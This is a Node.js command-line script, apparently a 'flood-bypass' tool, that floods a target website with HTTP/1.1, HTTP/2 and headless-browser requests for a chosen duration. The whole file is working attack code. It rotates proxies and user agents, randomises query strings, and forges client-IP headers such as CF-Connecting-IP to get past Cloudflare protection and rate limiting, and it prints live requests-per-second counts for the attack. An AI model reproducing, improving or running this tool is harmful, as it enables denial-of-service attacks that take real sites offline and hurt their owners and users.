#!/usr/bin/env node

const puppeteer = require('puppeteer');
const axios = require('axios');
const http2 = require('http2');
const https = require('https');
const http = require('http');
const fs = require('fs');
const crypto = require('crypto');
const url = require('url');

// Colors for console output
const colors = {
    red: '\x1b[31m',
    green: '\x1b[32m',
    yellow: '\x1b[33m',
    blue: '\x1b[34m',
    cyan: '\x1b[36m',
    reset: '\x1b[0m'
};

console.log(`${colors.cyan}
╔══════════════════════════════════════════╗
║     ZxS3C FLOOD-BYPASS TOOL             ║
║     Cloudflare Bypass + Multi-Protocol   ║
╚══════════════════════════════════════════╝${colors.reset}`);

// Load proxy list
let proxyList = [];
let userAgentList = [];

try {
    if (fs.existsSync('proxy.txt')) {
        proxyList = fs.readFileSync('proxy.txt', 'utf-8').split('\n').filter(p => p.trim());
    }
    if (fs.existsSync('ua.txt')) {
        userAgentList = fs.readFileSync('ua.txt', 'utf-8').split('\n').filter(ua => ua.trim());
    }
} catch (err) {
    console.log(`${colors.yellow}[!] Error reading files, using defaults${colors.reset}`);
}

// Default lists if files don't exist
if (proxyList.length === 0) {
    proxyList = [
        '127.0.0.1:8080', '127.0.0.1:3128', '127.0.0.1:8118',
        '192.168.1.1:8080', '10.0.0.1:3128'
    ];
    fs.writeFileSync('proxy.txt', proxyList.join('\n'));
}

if (userAgentList.length === 0) {
    userAgentList = [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0'
    ];
    fs.writeFileSync('ua.txt', userAgentList.join('\n'));
}

// Parse command line arguments
const targetUrl = process.argv[2];
const timeLimit = parseInt(process.argv[3]) || 60;

if (!targetUrl) {
    console.log(`${colors.red}[!] Usage: node ZxS3C-flood-bypass.js <target> <time>${colors.reset}`);
    console.log(`${colors.yellow}[+] Example: node ZxS3C-flood-bypass.js https://example.com 60${colors.reset}`);
    process.exit(1);
}

const parsedUrl = url.parse(targetUrl);
const hostname = parsedUrl.hostname;
const protocol = parsedUrl.protocol;
const port = parsedUrl.port || (protocol === 'https:' ? 443 : 80);
const path = parsedUrl.path || '/';

let totalRequests = 0;
let isAttacking = true;
let rps = 0;
let lastTotal = 0;

// Helper functions
function randomString(len = 16) {
    return crypto.randomBytes(len).toString('hex').substring(0, len);
}

function randomIP() {
    return `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
}

function generateHeaders(userAgent) {
    return {
        'User-Agent': userAgent,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
        'Accept-Encoding': 'gzip, deflate, br',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1',
        'Cache-Control': 'no-cache',
        'X-Forwarded-For': randomIP(),
        'X-Real-IP': randomIP(),
        'CF-Connecting-IP': randomIP(),
        'True-Client-IP': randomIP(),
        'Referer': `https://${hostname}/`,
        'Origin': `https://${hostname}`
    };
}

// HTTP/2 Request (bypass Cloudflare)
async function sendHttp2Request(proxy, userAgent) {
    return new Promise((resolve) => {
        const [proxyHost, proxyPort] = proxy.split(':');
        
        try {
            const client = http2.connect(protocol === 'https:' ? `https://${hostname}` : `http://${hostname}`, {
                rejectUnauthorized: false,
                timeout: 10000
            });
            
            const randomPath = `${path}?${randomString(8)}=${randomString(10)}&_=${Date.now()}`;
            
            const req = client.request({
                ':method': 'GET',
                ':path': randomPath,
                ':scheme': protocol.replace(':', ''),
                'user-agent': userAgent,
                'x-forwarded-for': randomIP(),
                'cf-connecting-ip': randomIP()
            });
            
            req.setTimeout(5000, () => {
                req.close();
                client.close();
                resolve(false);
            });
            
            req.on('response', () => {
                totalRequests++;
                client.close();
                resolve(true);
            });
            
            req.on('error', () => {
                client.close();
                resolve(false);
            });
            
            req.end();
        } catch (err) {
            resolve(false);
        }
    });
}

// Standard HTTP/HTTPS request with proxy
async function sendHttpRequest(proxy, userAgent) {
    return new Promise((resolve) => {
        const [proxyHost, proxyPort] = proxy.split(':');
        
        const options = {
            hostname: hostname,
            port: port,
            path: `${path}?${randomString(8)}=${Date.now()}`,
            method: Math.random() > 0.5 ? 'GET' : 'POST',
            headers: generateHeaders(userAgent),
            timeout: 5000,
            rejectUnauthorized: false
        };
        
        const request = (protocol === 'https:' ? https : http).request(options, (res) => {
            res.resume();
            totalRequests++;
            resolve(true);
        });
        
        request.on('error', () => {
            resolve(false);
        });
        
        request.on('timeout', () => {
            request.destroy();
            resolve(false);
        });
        
        if (options.method === 'POST') {
            request.write(`data=${randomString(100)}`);
        }
        
        request.end();
    });
}

// Puppeteer bypass for Cloudflare (heavy but effective)
async function sendPuppeteerRequest(proxy, userAgent) {
    let browser = null;
    try {
        const [proxyHost, proxyPort] = proxy.split(':');
        
        browser = await puppeteer.launch({
            headless: true,
            args: [
                `--proxy-server=http://${proxyHost}:${proxyPort}`,
                `--user-agent=${userAgent}`,
                '--disable-web-security',
                '--disable-features=IsolateOrigins,site-per-process',
                '--no-sandbox',
                '--disable-setuid-sandbox'
            ]
        });
        
        const page = await browser.newPage();
        await page.setUserAgent(userAgent);
        await page.setExtraHTTPHeaders({
            'X-Forwarded-For': randomIP(),
            'CF-Connecting-IP': randomIP()
        });
        
        await page.goto(targetUrl, { 
            waitUntil: 'networkidle2', 
            timeout: 15000 
        });
        
        await page.close();
        await browser.close();
        totalRequests++;
        return true;
    } catch (err) {
        if (browser) await browser.close();
        return false;
    }
}

// Main attack function
async function startAttack() {
    console.log(`${colors.green}[+] Target: ${targetUrl}${colors.reset}`);
    console.log(`${colors.green}[+] Duration: ${timeLimit} seconds${colors.reset}`);
    console.log(`${colors.green}[+] Proxies: ${proxyList.length}${colors.reset}`);
    console.log(`${colors.green}[+] User Agents: ${userAgentList.length}${colors.reset}`);
    console.log(`${colors.yellow}[+] Starting flood attack...${colors.reset}\n`);
    
    const endTime = Date.now() + (timeLimit * 1000);
    
    // RPS display interval
    const rpsInterval = setInterval(() => {
        const currentRPS = totalRequests - lastTotal;
        lastTotal = totalRequests;
        console.log(`${colors.cyan}[*] RPS: ${currentRPS} | Total: ${totalRequests} | Time left: ${Math.max(0, (endTime - Date.now()) / 1000).toFixed(0)}s${colors.reset}`);
    }, 1000);
    
    // Main attack loop
    while (Date.now() < endTime && isAttacking) {
        const proxy = proxyList[Math.floor(Math.random() * proxyList.length)];
        const userAgent = userAgentList[Math.floor(Math.random() * userAgentList.length)];
        
        // Choose attack method randomly
        const method = Math.random();
        
        try {
            if (method < 0.1) {
                // 10% Puppeteer requests (heavy bypass)
                await sendPuppeteerRequest(proxy, userAgent);
            } else if (method < 0.4) {
                // 30% HTTP/2 requests (bypass)
                await sendHttp2Request(proxy, userAgent);
            } else {
                // 60% Standard HTTP requests
                await sendHttpRequest(proxy, userAgent);
            }
        } catch (err) {
            // Silent fail
        }
        
        // Small delay to prevent rate limiting
        await new Promise(resolve => setTimeout(resolve, 10));
    }
    
    clearInterval(rpsInterval);
    console.log(`\n${colors.green}[✓] Attack finished! Total requests: ${totalRequests}${colors.reset}`);
    process.exit(0);
}

// Handle Ctrl+C
process.on('SIGINT', () => {
    console.log(`\n${colors.yellow}[!] Stopping attack...${colors.reset}`);
    isAttacking = false;
    setTimeout(() => process.exit(0), 1000);
});

// Start the attack
startAttack().catch(console.error);